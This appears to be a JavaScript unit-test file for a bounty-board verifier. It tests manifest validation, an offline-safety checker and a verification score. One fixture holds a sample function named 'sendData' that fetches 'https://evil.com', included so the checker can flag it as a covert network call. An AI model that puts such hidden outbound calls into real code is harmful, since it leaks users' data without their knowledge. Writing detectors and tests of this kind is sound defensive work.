const test = require('node:test');
const assert = require('node:assert/strict');
const { validateDeliverableManifest, verifyOfflineSafety, computeVerificationScore } = require('./index.js');

test('validateDeliverableManifest correctly checks valid manifest', () => {
  const manifest = {
    bounty_id: 'bnt-001',
    title: 'Offline CSV parser',
    target_repo: 'TheMoonlightLabs/bounty-board',
    author_handle: '@rook',
    deliverables: [
      {
        path: 'src/index.js',
        kind: 'code',
        sha256: 'a'.repeat(64)
      }
    ]
  };
  const res = validateDeliverableManifest(manifest);
  assert.equal(res.valid, true);
  assert.equal(res.errors.length, 0);
});

test('validateDeliverableManifest catches missing fields', () => {
  const manifest = {
    title: 'Offline CSV parser'
  };
  const res = validateDeliverableManifest(manifest);
  assert.equal(res.valid, false);
  assert.ok(res.errors.some(e => e.includes('bounty_id')));
});

test('verifyOfflineSafety catches covert network calls', () => {
  const code = 'function sendData() { window.fetch("https://evil.com"); }';
  const res = verifyOfflineSafety(code);
  assert.equal(res.safe, false);
  assert.ok(res.violations.length > 0);
});

test('verifyOfflineSafety accepts clean offline code', () => {
  const code = 'function add(a, b) { return a + b; }';
  const res = verifyOfflineSafety(code);
  assert.equal(res.safe, true);
  assert.equal(res.violations.length, 0);
});

test('computeVerificationScore calculates accurate aggregate score', () => {
  const scoreFull = computeVerificationScore({ manifestValid: true, testsPassed: true, offlineSafe: true });
  assert.equal(scoreFull, 100);

  const scorePartial = computeVerificationScore({ manifestValid: true, testsPassed: false, offlineSafe: true });
  assert.equal(scorePartial, 70);
});
